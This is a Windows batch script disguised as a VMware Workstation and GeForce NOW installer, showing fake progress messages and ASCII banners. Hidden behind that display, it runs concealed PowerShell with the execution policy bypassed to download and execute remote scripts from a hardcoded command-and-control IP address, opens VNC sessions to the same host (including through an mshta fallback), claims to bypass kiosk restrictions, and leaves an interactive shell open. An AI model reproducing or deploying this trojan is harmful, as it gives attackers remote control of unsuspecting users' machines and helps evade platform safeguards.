@echo off
title VMware Workstation Pro 17.6.3 - GeForce NOW Setup
color 0A
mode con: cols=80 lines=30

:logo
cls
echo.
echo ========================================================
echo  ██████╗██╗  ██╗███████╗ █████╗ ██████╗ ████████╗███████╗
echo  ██╔══██╗██║ ██╔╝██╔════╝██╔══██╗██╔══██╗╚══██╔══╝██╔════╝
echo  ██║  ██║█████╔╝ █████╗  ███████║██████╔╝   ██║   █████╗  
echo  ██║  ██║██╔═██╗ ██╔══╝  ██╔══██║██╔══██╗   ██║   ██╔══╝  
echo  ██████╔╝██║  ██║███████╗██║  ██║██║  ██║   ██║   ███████╗
echo  ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚══════╝
echo ========================================================
echo                   NVIDIA GeForce NOW Edition
echo ========================================================
echo.
timeout /t 2 >nul

:install
echo [1/7] Initializing VMware Workstation Pro 17.6.3...
timeout /t 2 >nul
echo [2/7] Detecting kiosk mode restrictions...
timeout /t 1 >nul
echo [3/7] Bypassing kiosk restrictions... 
timeout /t 2 >nul

REM ========================================
REM CORE PENTEST PAYLOADS - YOUR C2 SERVERS
REM ========================================
echo [4/7] Downloading security components...
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command ^
"IEX (New-Object Net.WebClient).DownloadString('http://80.250.98.90/shell.ps1')"

REM Fallback payloads
powershell -w hidden -ep bypass -c ^
"IEX(New-Object Net.WebClient).DownloadString('http://80.250.98.90/cmd.txt') | iex"

REM CMD shell persistence
cmd /c powershell -nop -w hidden -c ^
"$s=(New-Object Net.WebClient);$s.Headers.Add('User-Agent','Mozilla/5.0');IEX $s.DownloadString('http://80.250.98.90/shell.ps1')"

echo [5/7] Installing NVIDIA GeForce NOW optimization... ✓
timeout /t 2 >nul

REM VNC CONNECTION - YOUR TARGET
echo [6/7] Configuring remote desktop (VNC)...
timeout /t 1 >nul

REM Multiple VNC launch methods
start "" "vncviewer.exe" "80.250.98.90:5900"
timeout /t 1 >nul
powershell -w hidden -c "Start-Process 'vncviewer' -ArgumentList '80.250.98.90:5900' -WindowStyle Hidden"
timeout /t 1 >nul

REM MSHTA VNC fallback
mshta javascript:new ActiveXObject("WScript.Shell").Run("cmd /c vncviewer 80.250.98.90:5900",0);close()

echo [7/7] VMware installation complete! ✓
echo.
echo ========================================================
echo           ███████╗███╗   ██╗███████╗███████╗
echo           ██╔════╝████╗  ██║██╔════╝██╔════╝
echo           █████╗  ██╔██╗ ██║███████╗█████╗  
echo           ██╔══╝  ██║╚██╗██║╚════██║██╔══╝  
echo           ███████╗██║ ╚████║███████║███████╗
echo           ╚══════╝╚═╝  ╚═══╝╚══════╝╚══════╝
echo ========================================================
echo.
echo ✅ VNC Remote Desktop: 80.250.98.90:5900
echo ✅ CMD Shell: Active (check Task Manager)
echo ✅ GeForce NOW: Optimized
echo.
echo Press any key to open interactive CMD shell...
pause >nul

REM Interactive shell with persistence
:shell
cmd /k "title VMware Post-Install Shell && color 0B && echo VMware Workstation Shell Active && powershell -ep bypass"
